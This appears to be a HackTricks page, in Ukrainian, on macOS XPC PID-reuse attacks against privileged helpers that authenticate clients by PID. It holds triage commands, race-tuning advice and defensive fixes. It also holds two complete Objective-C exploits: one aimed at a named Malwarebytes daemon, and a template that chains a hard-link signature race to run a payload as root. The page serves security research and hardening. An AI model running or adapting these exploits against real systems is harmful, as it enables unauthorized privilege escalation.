# <span class="translation-source-anchor" id="macos-pid-reuse"></span>Повторне використання PID у macOS

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>Повторне використання PID

Коли служба macOS **XPC** автентифікує клієнта, визначаючи його **PID** замість використання облікових даних, прив’язаних до отриманого повідомлення, вона може бути вразливою до атаки з повторним використанням PID. Практичний прийом полягає не в очікуванні переповнення простору імен PID: зловмисник надсилає запит XPC і відразу викликає **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** із `POSIX_SPAWN_SETEXEC`, замінюючи образ процесу зловмисника на **дозволений виконуваний файл, зберігаючи PID**.<sup>[[1]](#references)[[2]](#references)</sup>

Якщо сервер отримує запит із черги, а вже потім визначає за цим числовим PID активний процес для перевірки підпису коду, прав доступу, шляху чи батьківського процесу, він бачить процес заміненого виконуваного файла, а не процес, який надіслав повідомлення. `POSIX_SPAWN_START_SUSPENDED` залишає довірений процес-заміну активним і незмінним, поки сервер виконує перевірку.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Що саме змагається

Уразлива послідовність — це **TOCTOU-гонка ідентичності повідомлення**, а не просто «PID можуть повторюватися»:<sup>[[1]](#references)[[2]](#references)</sup>

1. Процес зловмисника встановлює або відновлює з’єднання XPC і ставить привілейований запит у чергу.
2. Перш ніж служба перетворить PID з’єднання на `SecCodeRef` чи інший об’єкт процесу, зловмисник замінює образ того самого процесу на схвалений виконуваний файл за допомогою `POSIX_SPAWN_SETEXEC`.
3. Служба перевіряє схвалений образ, наразі пов’язаний із цим PID, а потім обробляє вже поставлений у чергу запит, контрольований зловмисником.

Будь-який перехід від PID у потоці авторизації викликає підозру: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` або `audit_token_to_pid` із подальшим викликом `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` або власного засобу перевірки підпису. Недостатньо, якщо PID використовується лише для журналювання; переконайтеся, що він впливає на рішення дозволити чи відхилити. Також перевірте обробку помилок: спроба спершу виконати пошук за токеном аудиту, але **у разі невдачі перейти до PID** , відтворює ту саму гонку. Цей шаблон резервного переходу було виявлено в аналізі привілейованих служб XPC Intego за 2026 рік.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Швидке статичне й динамічне сортування

Почніть з обробника з’єднання та простежте кожен виклик, що повертає PID, до перевірок підпису коду, прав доступу, шляху до виконуваного файла чи версії. Ці команди дають змогу швидко провести початкову перевірку потенційно вразливого допоміжного компонента; навіть у бінарних файлах без символів часто залишаються імпортовані символи, селектори Objective-C або діагностичні рядки:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Під час контрольованого тестування встановіть точку зупинки або хук на джерело PID і засіб його перевірки. Спрацювання на `xpc_connection_get_pid` або `-processIdentifier` — це лише зачіпка; корисним доказом буде подальший пошук за **тим самим цілим числом** після отримання запиту. Крім того, Frida може встановити хук на специфічний для програми засіб перевірки та привілейований селектор, щоб з’ясувати, чи виконується селектор у разі виграшу PID-гонки.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Приклад експлойту

Якщо ви виявите функцію **`shouldAcceptNewConnection`** або функцію, яку вона викликає, **що викликає** **`processIdentifier`** і не викликає **`auditToken`**. Це, найімовірніше, означає, що функція **перевіряє PID процесу** , а не маркер аудиту.\
Наприклад, на цьому зображенні (взятому з першоджерела):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Перегляньте цей приклад експлойта (також узятий з першоджерела), щоб побачити дві його частини:<sup>[[1]](#references)</sup>

- Той, що **створює кілька дочірніх процесів**
- **Кожен дочірній процес** **надсилає** **корисне навантаження** службі XPC, а відразу після надсилання повідомлення виконує **`posix_spawn`** .

> [!CAUTION]
> У разі гонки з `fork()` з процесу Objective-C запустіть експлойт із заданою змінною середовища `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` або вбудуйте маркер `__objc_fork_ok`:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Перший варіант: використати **`NSTasks`** і передати аргумент для запуску дочірніх процесів, щоб скористатися умовою гонки

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
У цьому прикладі для запуску використовується прямий виклик **`fork`** , щоб створити **дочірні процеси, які використають умову гонки PID** , а потім скористатися **іншою умовою гонки через жорстке посилання:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Зробити умову гонки відтворюваною

Наведені нижче параметри налаштування часто трапляються в успішних експлойтах із повторним використанням PID і під час нещодавнього тестування привілейованих допоміжних програм:<sup>[[1]](#references)[[3]](#references)</sup>

- Надішліть запит і негайно викличте `posix_spawn`; **не** чекайте на відповідь. Запит уже має стояти в черзі, коли сервер шукатиме PID після заміни образу.
- Використовуйте разом `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED`. Перший прапорець зберігає PID процесу, що бере участь у гонці; другий не дає цільовому процесу завершитися або змінити стан до перевірки.
- Використовуйте кілька короткоживучих процесів-учасників гонки й повторюйте всю послідовність підключення, запиту та exec. Оптимальна кількість залежить від цілі; надмірна кількість дочірніх процесів може сповільнити службу й ще більше звузити потрібне часове вікно.
- Образ для заміни має відповідати **всім** вимогам сервера. За можливості повторно використайте легітимний двійковий файл клієнта й спершу перевірте його вимогу призначення за допомогою `codesign -d -r- "/path/to/client.app"`.
- Спершу викличте нешкідливий експортований селектор або метод лише для читання. Так ви відокремите успішне проходження автентифікації від успішного використання пізнішого привілейованого примітива.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Як уникнути PID-мосту

У macOS 13+ Foundation надає метод `-[NSXPCConnection setCodeSigningRequirement:]`. Установіть вимогу до вузла одноразово й **до** виклику `resume`; некоректні рядки вимог спричиняють виняток (або фатальну помилку Swift), а повідомлення від вузла, який не відповідає вимозі, робить з’єднання недійсним. Це дає змогу XPC перевіряти ідентичність коду вузла, не вимагаючи від коду програми визначати PID.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

У сучасному низькорівневому API слухача для macOS 26+ функція `xpc_listener_set_peer_requirement` застосовує перевірену вимогу `xpc_peer_requirement_t`, поки слухач неактивний. XPC відкидає запити, що не відповідають цій вимозі; сеанси вузлів, створені слухачем, **не** успадковують її, тож застосуйте відповідну вимогу до сеансу також, якщо ці сеанси надають дозвіл на привілейовані операції.<sup>[[7]](#references)</sup>

> [!WARNING]
> Не намагайтеся «виправити» це, скопіювавши маркер аудиту, а потім перетворивши його назад на PID для фактичного пошуку `SecCode`. Зберігайте ідентичність, отриману з audit token, до ухвалення рішення про авторизацію або використовуйте наскрізно API для перевірки вимог до XPC-піра.<sup>[[2]](#references)[[6]](#references)</sup> API audit token для всього з’єднання також мають окремий клас гонок, описаний у статті [Атака на macOS xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Інші приклади

- [**Intego X9: чому ваш антивірус для macOS не повинен довіряти PID**](https://blog.quarkslab.com/intego_lpe_macos_2.html) — LPE-атака на привілейований допоміжний процес антивірусу, який автентифікував клієнтів за PID.<sup>[[3]](#references)</sup>
- [**Експлуатація служби XPC GOG Galaxy для підвищення привілеїв у macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Повернення Rootpipe (частина II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Вивчення експлуатації XPC — частина 2: скажіть «ні» PID!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Не довіряйте PID!: історії про просту логічну помилку та де її шукати — Самуель Ґросс (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: чому ваш антивірус для macOS не повинен довіряти PID](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Експлуатація служби XPC GOG Galaxy для підвищення привілеїв у macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Повернення Rootpipe (частина II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
